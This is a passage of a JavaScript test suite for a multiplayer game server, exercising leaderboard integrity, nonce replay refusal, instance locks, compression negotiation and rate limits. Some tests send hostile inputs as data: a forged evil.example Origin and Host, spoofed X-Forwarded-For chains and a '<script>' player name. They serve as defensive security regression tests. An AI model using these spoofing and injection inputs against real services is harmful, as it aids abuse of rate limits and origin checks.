  speedRows.push({ id: 'fast-lowkill', level: 1, kills: 1, time: 30, date: '2026-12-23' });
  assert.ok(retainScores(speedRows).some(r => r.id === 'fast-lowkill'), 'speed union retention keeps fastest clear');
  const hiddenRows = Array.from({ length: 100 }, (_, i) => ({ id: `hidden-${i}`, level: 1, kills: 100, time: 60, date: '2026-12-23', hidden: true }));
  hiddenRows.push({ id: 'visible-low', level: 1, kills: 1, time: 600, date: '2026-12-23' });
  const hiddenKept = retainScores(hiddenRows);
  assert.ok(hiddenKept.some(r => r.id === 'visible-low'), 'hidden rows cannot starve visible board');
  assert.equal(hiddenKept.filter(r => r.hidden).length, 100, 'hidden retention separately bounded');

  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-store-integrity-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = new LeaderboardStore(dir);
  const entry = { id: 'dup-1', name: 'A', hero: 'david', level: 1, kills: 5, time: 60, verified: true, date: '2026-12-23' };
  assert.equal(store.addScore(entry), 1);
  assert.equal(store.addScore(entry), 1); // retry does not duplicate
  // Rank is per chapter: first level-2 score ranks 1, not behind level 1.
  assert.equal(store.addScore({ ...entry, id: 'lvl2-first', level: 2, kills: 1 }), 1);
  assert.equal(store.listScores({}).length, 2);
  assert.equal(store.listScores({ limit: 0 }).length, 1); // limit clamps, never dumps/empties
  // Persist failure (main file replaced by a directory) rolls memory back
  // to exactly what disk holds: no phantom score, nonce not consumed.
  fs.rmSync(path.join(dir, 'leaderboard.json'));
  fs.mkdirSync(path.join(dir, 'leaderboard.json'));
  assert.throws(() => store.addScore({ ...entry, id: 'phantom' }));
  assert.deepEqual(store.listScores({}).map(s2 => s2.level).sort(), [1, 2]);
  assert.throws(() => store.consumeNonce('nonce-1', Date.now() + 60000, Date.now()));
  assert.equal(store.data.usedNonces['nonce-1'], undefined);
  assert.ok(!fs.readdirSync(dir).some(f => f.includes('.tmp-')), 'failed persist leaks no temp file');
});

test('store: submitScore is atomic (nonce + row, one persist, replay refused)', t => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-store-atomic-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = new LeaderboardStore(dir);
  const entry = { id: 'atomic-1', name: 'A', hero: 'david', level: 1, kills: 5, time: 60, verified: true, date: '2026-12-24' };
  assert.equal(store.submitScore(entry, 'a'.repeat(64), Date.now() + 60000, Date.now()), 1);
  assert.equal(store.submitScore({ ...entry, id: 'atomic-2' }, 'a'.repeat(64), Date.now() + 60000, Date.now()), false, 'replay refused');
  assert.equal(store.listScores({}).length, 1);
  // Persist failure: neither the row nor the nonce may survive in memory.
  fs.rmSync(path.join(dir, 'leaderboard.json'));
  fs.mkdirSync(path.join(dir, 'leaderboard.json'));
  assert.throws(() => store.submitScore({ ...entry, id: 'atomic-3' }, 'b'.repeat(64), Date.now() + 60000, Date.now()));
  assert.equal(store.data.usedNonces['b'.repeat(64)], undefined, 'token not burned by failed submit');
  assert.ok(!store.listScores({}).some(s => s.id === 'atomic-3'));
});

test('corrupt moderation store fails the score API closed (503)', async t => {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-mod-corrupt-'));
  t.after(() => fs.rmSync(dataDir, { recursive: true, force: true }));
  fs.writeFileSync(path.join(dataDir, 'moderation.json'), '{corrupt');
  fs.writeFileSync(path.join(dataDir, 'moderation.json.bak'), '{also-corrupt');
  const ctx = await startApp(t, { dataDir });
  assert.equal(ctx.app.moderation.healthy, false);
  assert.equal((await api(ctx, 'POST', '/api/session', { body: {} })).res.status, 503);
  assert.equal((await api(ctx, 'POST', '/api/runs', { body: { level: 1 } })).res.status, 503);
  assert.equal((await api(ctx, 'GET', '/api/leaderboard')).res.status, 503);
});

test('trust proxy: spoofed first XFF cannot rotate limiter; origin needs configured host', async t => {
  const ctx = await startApp(t, { trustProxy: true, sessionRateLimit: 2, publicOrigin: 'https://play.example' });
  // Evil Origin + evil Host against configured public origin: refused.
  const evil = await api(ctx, 'POST', '/api/session', { body: {}, origin: 'https://evil.example', headers: { Host: 'evil.example' } });
  assert.equal(evil.res.status, 403);
  assert.notEqual(evil.res.headers.get('access-control-allow-origin'), 'https://evil.example');
  // http scheme for https public origin refused.
  const httpOrigin = await api(ctx, 'POST', '/api/session', { body: {}, origin: 'http://play.example' });
  assert.equal(httpOrigin.res.status, 403);
  // Appending-proxy chain: rotating spoofed first entry, constant real
  // client second — limiter identity stays the real client.
  for (let i = 0; i < 2; i++) {
    const r = await api(ctx, 'POST', '/api/session', {
      body: {}, origin: 'https://play.example',
      headers: { 'X-Forwarded-For': `10.0.0.${i + 1}, 203.0.113.7`, 'X-Forwarded-Proto': 'http, https' },
    });
    assert.equal(r.res.status, 200);
    assert.match(r.setCookie || '', /Secure/, 'trusted proto chain yields Secure cookie');
  }
  const third = await api(ctx, 'POST', '/api/session', {
    body: {}, origin: 'https://play.example',
    headers: { 'X-Forwarded-For': '10.9.9.9, 203.0.113.7' },
  });
  assert.equal(third.res.status, 429, 'spoof rotation does not bypass');
  // Invalid allowlist entries are dropped at config load.
  const cfg = envConfig({ ELAH_ALLOWED_ORIGINS: 'https://ok.example,https://bad.example/,*,null,https://x.example/path', ELAH_PUBLIC_ORIGIN: 'https://play.example/' });
  assert.deepEqual(cfg.allowedOrigins, ['https://ok.example']);
  assert.equal(cfg.publicOrigin, null);
});

test('second instance on one data dir fails online closed; lock frees on shutdown', async t => {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-lock-'));
  t.after(() => fs.rmSync(dataDir, { recursive: true, force: true }));
  const first = await startApp(t, { dataDir });
  assert.equal(first.app.instanceLock.held, true);
  assert.equal(first.app.onlineReady(), true);
  const second = await startApp(t, { dataDir });
  assert.equal(second.app.instanceLock.held, false, 'second instance cannot take the lock');
  assert.equal(second.app.onlineReady(), false, 'second instance online fails closed');
  const health = await rawGet(second, '/healthz');
  assert.equal(JSON.parse(health.body).online, false);
  // Static still serves on the second process; only online/admin close.
  assert.equal((await rawGet(second, '/js/game.js')).status, 200);
  // The HTTP API shares the onlineReady gate: no sessions/leaderboard
  // from a process that does not own the data directory.
  assert.equal((await api(second, 'POST', '/api/session', { body: {} })).res.status, 503);
  assert.equal((await api(second, 'GET', '/api/leaderboard')).res.status, 503);
  await first.app.shutdown();
  const third = await startApp(t, { dataDir });
  assert.equal(third.app.instanceLock.held, true, 'lock is reusable after owner shutdown');
  assert.equal(third.app.onlineReady(), true);
});

test('stale instance lock (crashed owner) can be taken over', async t => {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-lock-stale-'));
  t.after(() => fs.rmSync(dataDir, { recursive: true, force: true }));
  const lockFile = path.join(dataDir, 'instance.lock');
  fs.writeFileSync(lockFile, JSON.stringify({ token: 'dead-owner', pid: 999999 }));
  const old = new Date(Date.now() - 60_000);
  fs.utimesSync(lockFile, old, old);
  const ctx = await startApp(t, { dataDir });
  assert.equal(ctx.app.instanceLock.held, true);
  assert.equal(ctx.app.onlineReady(), true);
});


test('HTTP API requires the single-instance assertion, like the WebSocket', async t => {
  const ctx = await startApp(t, { singleInstance: false });
  assert.equal(ctx.app.onlineReady(), false);
  assert.equal((await api(ctx, 'POST', '/api/session', { body: {} })).res.status, 503);
  assert.equal((await api(ctx, 'GET', '/api/leaderboard')).res.status, 503);
  assert.equal((await api(ctx, 'GET', '/healthz')).json.online, false);
});

test('instance lock stale takeover cannot steal a rival fresh lock', t => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-lock-race-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const lockFile = path.join(dir, 'instance.lock');
  // Rival completed its takeover after we observed a stale lock: the
  // file now carries the rival token with a fresh mtime. Our takeover
  // must restore it intact and fail closed, leaving no aside files.
  fs.writeFileSync(lockFile, JSON.stringify({ token: 'rival-token', pid: 4242 }));
  const lock = new InstanceLock(dir);
  const staleObserved = { ino: -1, mtimeMs: Date.now() - STALE_MS - 1000, token: 'dead-owner' };
  assert.equal(lock._takeoverStale(staleObserved), false);
  assert.equal(lock.held, false);
  assert.equal(JSON.parse(fs.readFileSync(lockFile, 'utf8')).token, 'rival-token', 'rival lock restored');
  assert.deepEqual(fs.readdirSync(dir), ['instance.lock'], 'no aside files leaked');
  // Owner heartbeated after our staleness check (same inode/token,
  // fresh mtime): also restored, never stolen.
  const old = new Date(Date.now() - STALE_MS - 1000);
  fs.utimesSync(lockFile, old, old);
  const observed = lock._observe();
  const nowDate = new Date();
  fs.utimesSync(lockFile, nowDate, nowDate); // heartbeat lands
  assert.equal(lock._takeoverStale(observed), false);
  assert.equal(JSON.parse(fs.readFileSync(lockFile, 'utf8')).token, 'rival-token');
  // Genuinely stale and unchanged: takeover succeeds.
  fs.utimesSync(lockFile, old, old);
  assert.equal(lock.acquire(), true);
  assert.equal(lock.held, true);
  assert.equal(JSON.parse(fs.readFileSync(lockFile, 'utf8')).token, lock.token);
  lock.release();
  assert.equal(fs.existsSync(lockFile), false);
});

test('static compression honours Accept-Encoding q values, HEAD and ETag lists', async t => {
  const big = "const Q = (() => { const raw = new URLSearchParams(location.search); return raw; })(); for (const k of ['q','challenge','nomusic','intro']) {} const BOT = false; const QA_SPEED = 1; const BOT_MENU = false; const QA_RENDER = 1; const HD = 0; const LQ = null, LQO = null; const SHOT_X = 1;\n" + 'x'.repeat(5000) + '\n';
  const ctx = await startApp(t, { staticDir: makeBundle(t, { gameJs: big }) });
  const get = (headers, method = 'GET') => fetch(ctx.base + '/js/game.js', { headers, method });
  // br refused by q=0: gzip is used, never Brotli.
  let r = await get({ 'Accept-Encoding': 'br;q=0, gzip' });
  assert.equal(r.headers.get('content-encoding'), 'gzip');
  await r.arrayBuffer();
  // Everything refused: identity, no content-encoding.
  r = await get({ 'Accept-Encoding': 'gzip;q=0, br;q=0' });
  assert.equal(r.headers.get('content-encoding'), null);
  assert.equal((await r.text()).length, big.length);
  // Higher q wins over server preference.
  r = await get({ 'Accept-Encoding': 'br;q=0.2, gzip;q=0.9' });
  assert.equal(r.headers.get('content-encoding'), 'gzip');
  await r.arrayBuffer();
  // Wildcard covers unlisted codings; br preferred on tie.
  r = await get({ 'Accept-Encoding': '*;q=0.5' });
  assert.equal(r.headers.get('content-encoding'), 'br');
  const getLen = r.headers.get('content-length');
  const etag = r.headers.get('etag');
  await r.arrayBuffer();
  // HEAD: same encoding/length as GET, empty body.
  r = await get({ 'Accept-Encoding': '*;q=0.5' }, 'HEAD');
  assert.equal(r.headers.get('content-encoding'), 'br');
  assert.equal(r.headers.get('content-length'), getLen);
  assert.equal(await r.text(), '');
  // If-None-Match list and '*' match.
  r = await get({ 'Accept-Encoding': '*;q=0.5', 'If-None-Match': '"nope", ' + etag });
  assert.equal(r.status, 304);
  r = await get({ 'If-None-Match': '*' });
  assert.equal(r.status, 304);
  // identity;q=0 with no acceptable coding is 406, not identity.
  r = await get({ 'Accept-Encoding': 'identity;q=0, br;q=0, gzip;q=0' });
  assert.equal(r.status, 406);
});

test('§74 identity;q=0 holds for small/incompressible/range; If-Range and invalid ranges', async t => {
  const big = "const Q = (() => { const raw = new URLSearchParams(location.search); return raw; })(); for (const k of ['q','challenge','nomusic','intro']) {} const BOT = false; const QA_SPEED = 1; const BOT_MENU = false; const QA_RENDER = 1; const HD = 0; const LQ = null, LQO = null; const SHOT_X = 1;\n" + 'x'.repeat(5000) + '\n';
  const ctx = await startApp(t, { staticDir: makeBundle(t, { gameJs: big, extraFiles: { 'assets/og.png': Buffer.alloc(4000, 7).toString('latin1') } }) });
  const get = (path, headers) => fetch(ctx.base + path, { headers });
  // Small file, identity refused, gzip acceptable: encoded, not identity.
  let r = await get('/index.html', { 'Accept-Encoding': 'gzip, identity;q=0' });
  assert.equal(r.status, 200);
  assert.equal(r.headers.get('content-encoding'), 'gzip');
  await r.arrayBuffer();
  // Small file, everything refused: 406.
  r = await get('/index.html', { 'Accept-Encoding': 'identity;q=0, gzip;q=0, br;q=0' });
  assert.equal(r.status, 406);
  await r.arrayBuffer();
  // Incompressible file, identity refused: encoded or 406, never identity.
  r = await get('/assets/og.png', { 'Accept-Encoding': 'gzip, identity;q=0' });
  assert.ok(r.status === 406 || r.headers.get('content-encoding') === 'gzip', 'no refused identity for incompressible');
  await r.arrayBuffer();
  // Range + identity refused + gzip acceptable: range dropped, encoded 200.
  r = await get('/js/game.js', { 'Accept-Encoding': 'gzip, identity;q=0', Range: 'bytes=0-9' });
  assert.equal(r.status, 200);
  assert.equal(r.headers.get('content-encoding'), 'gzip');
  await r.arrayBuffer();
  // Range + identity acceptable: 206 identity slice still works.
  r = await get('/js/game.js', { Range: 'bytes=0-9' });
  assert.equal(r.status, 206);
  assert.equal((await r.text()).length, 10);
  // Stale If-Range validator: Range ignored, full 200.
  r = await get('/js/game.js', { Range: 'bytes=0-9', 'If-Range': '"stale-etag"' });
  assert.equal(r.status, 200);
  assert.equal((await r.text()).length, big.length);
  r = await get('/js/game.js', { Range: 'bytes=0-9', 'If-Range': 'Wed, 21 Oct 2015 07:28:00 GMT' });
  assert.equal(r.status, 200);
  await r.arrayBuffer();
  // Invalid ranges are ignored (200), valid past-end is 416.
  for (const range of ['bytes=-0', 'bytes=5-3', 'bytes=-']) {
    r = await get('/js/game.js', { Range: range });
    assert.equal(r.status, 200, range + ' ignored');
    await r.arrayBuffer();
  }
  r = await get('/js/game.js', { Range: 'bytes=999999-' });
  assert.equal(r.status, 416);
  await r.arrayBuffer();
});

test('§74 websocket trickled and coalesced frames parse via chunk list', async t => {
  const ctx = await startApp(t);
  const cookie = await guestCookie(ctx);
  const ws = await wsConnect(ctx, { cookie });
  t.after(() => ws.destroy());
  // Build one masked list_rooms frame, then trickle it byte by byte.
  const payload = Buffer.from(JSON.stringify({ type: 'list_rooms' }));
  const mask = crypto.randomBytes(4);
  const masked = Buffer.from(payload);
  for (let i = 0; i < masked.length; i++) masked[i] ^= mask[i % 4];
  const frame = Buffer.concat([Buffer.from([0x81, 0x80 | payload.length]), mask, masked]);
  for (const byte of frame) {
    ws.socket.write(Buffer.from([byte]));
    await new Promise(r => setImmediate(r));
  }
  const list = await ws.waitFor(m => m.type === 'room_list');
  assert.ok(Array.isArray(list.rooms));
  // Two frames coalesced in one write both parse.
  ws.socket.write(Buffer.concat([frame, frame]));
  await ws.waitFor(m => m.type === 'room_list');
  await ws.waitFor(m => m.type === 'room_list');
  const server = fs.readFileSync(new URL('../server.js', import.meta.url), 'utf8');
  assert.match(server, /chunk list, not Buffer\.concat per chunk/);
  assert.ok(!server.includes('buffer = Buffer.concat([buffer, chunk])'), 'quadratic concat removed');
});

test('required shell parity: server list equals builder list and covers the SW precache', async t => {
  assert.deepEqual([...REQUIRED_SHELL_FILES], [...bundleExclusions.REQUIRED_SHELL_FILES],
    'server verification and build_web --check must require the identical shell');
  const sw = fs.readFileSync(new URL('../sw.js', import.meta.url), 'utf8');
  const precached = [...sw.matchAll(/'\.\/([^']+)'/g)].map(m => m[1])
    .filter(rel => !rel.includes('__')); // PRECACHE + PRECACHE_OPTIONAL entries
  assert.ok(precached.length >= 30, 'precache entries found');
  for (const rel of precached) assert.ok(REQUIRED_SHELL_FILES.includes(rel), `precached ${rel} is required shell`);
  // Omitting any single shell file fails server verification, however
  // self-consistent the manifest hashes are.
  for (const rel of REQUIRED_SHELL_FILES) {
    const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-shell-omit-'));
    t.after(() => fs.rmSync(dataDir, { recursive: true, force: true }));
    const app = createElahServer({
      config: { dataDir, staticDir: makeBundle(t, { omit: rel }) },
      log: { log() {}, error() {}, warn() {} },
    });
    assert.equal(app.staticReady, false, `bundle without ${rel} must not verify`);
    await app.shutdown();
  }
});

test('provenance parity: realism-low/med in a public bundle fail verification', async t => {
  for (const rel of ['assets/realism-low/tex/ground_d.jpg', 'assets/realism-med/tex/ground_d.jpg']) {
    const ctx = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { [rel]: 'texture-bytes' } }) });
    assert.equal(ctx.app.staticReady, false, `${rel} is provenance-gated, never public`);
    assert.equal((await rawGet(ctx, '/')).status, 503);
  }
});

test('cc0 prototypes are dev-source + dev-arena gated like other dev surfaces', async t => {
  const gated = await startApp(t, { staticDir: '', devSource: true, devArena: false });
  assert.equal((await rawGet(gated, '/assets/cc0-prototypes/manifest.json')).status, 404,
    'dev-source alone must not serve cc0 prototypes');
  assert.equal((await rawGet(gated, '/assets/realism-low/tex/ground_d.jpg')).status, 404,
    'realism-low stays realism-gated in dev source');
  const dev = await startApp(t, { staticDir: '', devSource: true, devArena: true });
  assert.equal((await rawGet(dev, '/assets/cc0-prototypes/manifest.json')).status, 200,
    'explicit dev-arena opt-in serves cc0 prototypes for character compare');
  // Public bundle mode never serves them, flags or not.
  const pub = await startApp(t, { devArena: true, realismDev: true });
  assert.equal((await rawGet(pub, '/assets/cc0-prototypes/manifest.json')).status, 404);
});

test('§58 nonce cap refuses instead of evicting; IPv6 /64 sub-limits; uppercase QA bundle refused', async t => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-nonce-cap-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const nowMs = Date.now();
  const usedNonces = {};
  for (let i = 0; i < MAX_NONCES - 1; i++) usedNonces[i.toString(16).padStart(64, '0')] = nowMs + 3600000; // §105 live-shaped hex nonce keys
  fs.writeFileSync(path.join(dir, 'leaderboard.json'), JSON.stringify({ version: 1, scores: [], usedNonces }));
  const store = new LeaderboardStore(dir);
  const entry = { id: 'cap-1', name: 'A', hero: 'david', level: 1, kills: 5, time: 60, verified: true, date: '2026-12-25' };
  assert.equal(store.submitScore(entry, 'a'.repeat(64), nowMs + 3600000, nowMs), 1);
  assert.equal(store.submitScore({ ...entry, id: 'cap-2' }, 'a'.repeat(64), nowMs + 3600000, nowMs), false, 'replay still refused at cap');
  assert.equal(store.submitScore({ ...entry, id: 'cap-3' }, 'b'.repeat(64), nowMs + 3600000, nowMs), 'capacity');
  assert.equal(store.consumeNonce('c'.repeat(64), nowMs + 3600000, nowMs), 'capacity');
  assert.ok(store.data.usedNonces['a'.repeat(64)], 'unexpired nonce never evicted');
  assert.equal(store.listScores({}).length, 1, 'capacity refusal records no row');
  // After expiry the same submission succeeds.
  assert.equal(store.submitScore({ ...entry, id: 'cap-3' }, 'b'.repeat(64), nowMs + 7200000, nowMs + 3600001), 2);
  // A store already over the unexpired cap fails closed, never slices.
  const overDir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-nonce-over-'));
  t.after(() => fs.rmSync(overDir, { recursive: true, force: true }));
  const over = {};
  for (let i = 0; i < MAX_NONCES + 1; i++) over[i.toString(16).padStart(64, '0')] = nowMs + 3600000;
  fs.writeFileSync(path.join(overDir, 'leaderboard.json'), JSON.stringify({ version: 1, scores: [], usedNonces: over }));
  assert.equal(new LeaderboardStore(overDir).healthy, false);

  // Rotating addresses inside one IPv6 /64 share the session sub-limit.
  const ctx = await startApp(t, { trustProxy: true, sessionRateLimit: 2, apiRateLimit: 1000, publicOrigin: 'https://play.example' });
  const statuses = [];
  for (let i = 1; i <= 4; i++) {
    const r = await api(ctx, 'POST', '/api/session', { body: {}, origin: 'https://play.example', headers: { 'X-Forwarded-For': `2001:db8:1:2::${i}` } });
    statuses.push(r.res.status);
  }
  assert.deepEqual(statuses, [200, 200, 429, 429]);
  const other64 = await api(ctx, 'POST', '/api/session', { body: {}, origin: 'https://play.example', headers: { 'X-Forwarded-For': '2001:db8:1:3::1' } });
  assert.equal(other64.res.status, 200, 'different /64 is a different bucket');

  // Uppercase .JS carrying QA markers fails server bundle verification.
  const bad = await startApp(t, { staticDir: makeBundle(t, { extraFiles: { 'js/extra.JS': 'window.__elah = {}; params.get("online")' } }) });
  assert.equal(bad.app.staticReady, false);
  const server = fs.readFileSync(new URL('../server.js', import.meta.url), 'utf8');
  assert.match(server, /sessionExp: session\.exp/);
  assert.match(server, /t >= client\.sessionExp/);
  assert.match(server, /function handleWsMessage[\s\S]*?now\(\) >= client\.sessionExp/, '§69 WS expiry per message');
  for (const route of ['session', 'board', 'runs', 'score']) {
    assert.ok(server.includes('`' + route + ':${abuseIpKey(ip)}`'), route);
  }
});

test('§59 manifest FIFO/symlink fails closed promptly; asset audit uses shared exclusions', async t => {
  const { spawnSync } = await import('node:child_process');
  for (const kind of ['fifo', 'symlink']) {
    const dir = makeBundle(t);
    const manifestPath = path.join(dir, 'build-manifest.json');
    fs.rmSync(manifestPath);
    if (kind === 'fifo') {
      const mk = spawnSync('mkfifo', [manifestPath], { encoding: 'utf8' });
      if (mk.status !== 0) continue; // platform without mkfifo
    } else {
      const target = path.join(dir, 'manifest-target.json');
      fs.writeFileSync(target, '{}');
      fs.symlinkSync(target, manifestPath);
    }
    const ctx = await startApp(t, { staticDir: dir });
    assert.equal(ctx.app.staticReady, false, kind);
    assert.equal((await rawGet(ctx, '/')).status, 503, kind);
  }
  const audit = fs.readFileSync(new URL('../scripts/audit_asset_compression.js', import.meta.url), 'utf8');
  assert.match(audit, /bundleExclusions\.excluded\(rel\)/);
  assert.match(audit, /'character-compare\.html'/);
  assert.doesNotMatch(audit, /const REALISM_FILES/);
  const server = fs.readFileSync(new URL('../server.js', import.meta.url), 'utf8');
  assert.match(server, /MAX_WS_FRAGMENTS = 64/);
  assert.match(server, /fragments\.length >= MAX_WS_FRAGMENTS/);
});

test('§63 canonical IP, stale intents, budgetAt, proto flag lookups', () => {
  const server = fs.readFileSync(new URL('../server.js', import.meta.url), 'utf8');
  assert.match(server, /b\.slice\(0, 10\)\.every\(x => x === 0\) && b\[10\] === 255/);
  assert.match(server, /split\('%'\)\[0\]/);
  assert.equal((server.match(/budgetAt = now\(\)/g) || []).length, 3);
  assert.ok((server.match(/now\(\) - player\.posAt > 3000/g) || []).length >= 5);
  assert.match(server, /Object\.hasOwn\(snap\.scoreFlags, row\.id\)/);
  const cli = fs.readFileSync(new URL('../scripts/moderation_admin.js', import.meta.url), 'utf8');
  assert.match(cli, /Object\.hasOwn\(snap\.scoreFlags, row\.id\)/);
  const ui = fs.readFileSync(new URL('../js/moderation-dev.js', import.meta.url), 'utf8');
  assert.match(ui, /Object\.hasOwn\(snapshot\.scoreFlags,s\.id\)/);
});

test('§65 global score mutation budget: two IPs exhaust it, invalid/replay spend none, token survives refusal', async t => {
  const nowRef = { t: Date.now() };
  const ADMIN = 'local-admin-token-at-least-32-characters';
  const ctx = await startApp(t, {
    trustProxy: true, publicOrigin: 'https://play.example',
    moderationAdmin: true, adminToken: ADMIN,
    globalScoreMutationLimit: 2, globalScoreMutationWindowMs: 60_000,
  }, nowRef);
  const origin = 'https://play.example';
  const fromIp = ip => ({ origin, headers: { 'X-Forwarded-For': ip } });
  const session = await api(ctx, 'POST', '/api/session', { body: {}, ...fromIp('203.0.113.1') });
  assert.equal(session.res.status, 200);
  const cookie = session.setCookie.split(';')[0];
  const tokens = [];
  for (let i = 0; i < 3; i++) {
    const run = await api(ctx, 'POST', '/api/runs', { body: { level: 1 }, cookie, ...fromIp('203.0.113.1') });
    assert.equal(run.res.status, 201);
    tokens.push(run.json.token);
  }
  nowRef.t += 65_000; // plausible clear age for a 60s level-1 score
  const score = token => ({ name: 'Delight', hero: 'david', level: 1, kills: 18, time: 60, token });
  // Invalid submissions are refused before the budget check and spend
  // none of it: both valid slots below are still available.
  assert.equal((await api(ctx, 'POST', '/api/score',
    { body: { ...score(tokens[0]), name: '<script>x</script>' }, cookie, ...fromIp('203.0.113.1') })).res.status, 400);
  assert.equal((await api(ctx, 'POST', '/api/score',
    { body: { ...score(tokens[0]), kills: 999 }, cookie, ...fromIp('203.0.113.1') })).res.status, 403);
  // Two different IPs each spend one slot: the cap is global, not per-IP.
  assert.equal((await api(ctx, 'POST', '/api/score',
    { body: score(tokens[0]), cookie, ...fromIp('203.0.113.1') })).res.status, 201);
  assert.equal((await api(ctx, 'POST', '/api/score',
    { body: score(tokens[1]), cookie, ...fromIp('203.0.113.2') })).res.status, 201);
  // Exhausted: a replay is still a 409 (peek before budget) and an
  // invalid payload still a 400, neither masked as a 429.
  assert.equal((await api(ctx, 'POST', '/api/score',
    { body: score(tokens[0]), cookie, ...fromIp('203.0.113.3') })).res.status, 409, 'replay spends no budget');
  assert.equal((await api(ctx, 'POST', '/api/score',
    { body: { ...score(tokens[2]), name: '<script>x</script>' }, cookie, ...fromIp('203.0.113.3') })).res.status, 400);
  // A fresh third IP is refused by the global bucket alone.
  const refused = await api(ctx, 'POST', '/api/score',
    { body: score(tokens[2]), cookie, ...fromIp('203.0.113.3') });
  assert.equal(refused.res.status, 429);
  assert.equal(refused.res.headers.get('retry-after'), '60');
  // Admin moderation is exempt while the score budget is exhausted.
  const mute = await fetch(ctx.base + '/api/admin/moderation/action', {
    method: 'POST',
    headers: { 'X-ELAH-Admin': ADMIN, Origin: origin, 'X-ELAH-Client': '1', 'Content-Type': 'application/json' },
    body: JSON.stringify({ action: 'mute', targetName: 'Mallory', minutes: 5, note: 'budget test' }),
  });
  assert.equal(mute.status, 201, 'admin succeeds while global score budget exhausted');
  // The report bucket is separate: a player report still persists.
  const cookieB = (await api(ctx, 'POST', '/api/session', { body: {}, ...fromIp('203.0.113.2') })).setCookie.split(';')[0];
  const a = await wsConnect(ctx, { cookie, origin });
  const b = await wsConnect(ctx, { cookie: cookieB, origin });
  t.after(() => { a.destroy(); b.destroy(); });
  a.send({ type: 'create_room', name: 'Alice', mode: 'coop', level: 1, hero: 'david', visibility: 'private' });
  const joined = await a.waitFor(m => m.type === 'room_joined');
  b.send({ type: 'join_room', code: joined.room.code, name: 'Bob', hero: 'benaiah' });
  const joinedB = await b.waitFor(m => m.type === 'room_joined');
  a.send({ type: 'report_player', targetId: joinedB.playerId, reason: 'chat' });
  await a.waitFor(m => m.type === 'report_received');
  // Fixed window: still refused at +59s, accepted at rollover with the
  // same run token the 429 left unconsumed.
  nowRef.t += 59_000;
  const stillRefused = await api(ctx, 'POST', '/api/score',
    { body: score(tokens[2]), cookie, ...fromIp('203.0.113.3') });
  assert.equal(stillRefused.res.status, 429);
  assert.equal(stillRefused.res.headers.get('retry-after'), '1');
  nowRef.t += 1_000;
  assert.equal((await api(ctx, 'POST', '/api/score',
    { body: score(tokens[2]), cookie, ...fromIp('203.0.113.3') })).res.status, 201,
    'same token succeeds after rollover: refusal did not consume it');
  const board = await api(ctx, 'GET', '/api/leaderboard', { ...fromIp('203.0.113.1') });
  assert.equal(board.json.scores.length, 3);
});

test('§65 store: hasUsedNonce peek, single stringify per mutation, no-op keeps inode', t => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-store-65-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = new LeaderboardStore(dir);
  const entry = { id: 's65-1', name: 'A', hero: 'david', level: 1, kills: 5, time: 60, verified: false, plausible: true, date: '2026-12-25' };
  assert.equal(store.hasUsedNonce('nonce-65'), false);
  assert.equal(store.submitScore(entry, 'nonce-65', Date.now() + 60000, Date.now()), 1);
  assert.equal(store.hasUsedNonce('nonce-65'), true, 'peek matches submitScore replay check');
  assert.equal(store.hasUsedNonce('nonce-other'), false);
  // Exactly one JSON.stringify of the mutated state, handed to _persist.
  const realStringify = JSON.stringify;
  let stringifyCalls = 0;
  JSON.stringify = (...args) => { stringifyCalls++; return realStringify(...args); };
  try { store.setScoreHidden('s65-1', true); } finally { JSON.stringify = realStringify; }
  assert.equal(stringifyCalls, 1, 'one stringify per _mutate');
  // No-op mutation persists nothing: same inode for main and backup.
  const file = path.join(dir, 'leaderboard.json');
  const inoBefore = fs.statSync(file).ino;
  const bakInoBefore = fs.statSync(file + '.bak').ino;
  store.setScoreHidden('s65-1', true); // already hidden
  assert.equal(fs.statSync(file).ino, inoBefore, 'no-op keeps main inode');
  assert.equal(fs.statSync(file + '.bak').ino, bakInoBefore, 'no-op keeps backup inode');
  // Clone rollback: a throwing mutation leaves no partial state.
  assert.throws(() => store._mutate(() => {
    store.data.scores.push({ ...entry, id: 'phantom-65' });
    store.data.usedNonces['nonce-phantom'] = Date.now() + 60000;
    throw new Error('refused');
  }), /refused/);
  assert.ok(!store.data.scores.some(s => s.id === 'phantom-65'));
  assert.equal(store.hasUsedNonce('nonce-phantom'), false);
});


test('§66 HTTP connection cap, lobby absolute lifetime, WS frame deadline wiring', async t => {
  const ctx = await startApp(t, { maxHttpConnections: 64 });
  assert.equal(ctx.app.server.maxConnections, 64);
  const src = fs.readFileSync(new URL('../server.js', import.meta.url), 'utf8');
  assert.match(src, /lobbyRoomMaxMs/);
  assert.match(src, /lobbyAgeMs > lobbyMaxMs/);
  assert.match(src, /wsFrameTimeoutMs/);
  assert.match(src, /incompleteFrameSince/);
  assert.match(src, /only a complete frame proves liveness/);
  assert.match(src, /ELAH_MAX_HTTP_CONNECTIONS/);
});

test('§70 disabled admin stays 404 after rate-limit threshold; room/PvP guards wired', async t => {
  const off = await startApp(t, { moderationAdmin: false, adminToken: SECRET, adminAuthRateLimit: 2 });
  for (let i = 0; i < 5; i++) {
    const res = await fetch(off.base + '/api/admin/moderation', { headers: { 'X-ELAH-Admin': SECRET } });
    assert.equal(res.status, 404, `attempt ${i + 1} must not fingerprint admin`);
  }
  const src = fs.readFileSync(new URL('../server.js', import.meta.url), 'utf8');
  assert.match(src, /adminConfiguredFor\(req\) && rateLimited/);
  assert.match(src, /finishedRoomMaxMs/);
  assert.match(src, /playingRoomMaxMs/);
  assert.match(src, /only lobby-progress\/gameplay intents count as room activity/);
  assert.match(src, /mode === 'pvp' && level !== 1/);
  const buildWeb = fs.readFileSync(new URL('../scripts/build_web.js', import.meta.url), 'utf8');
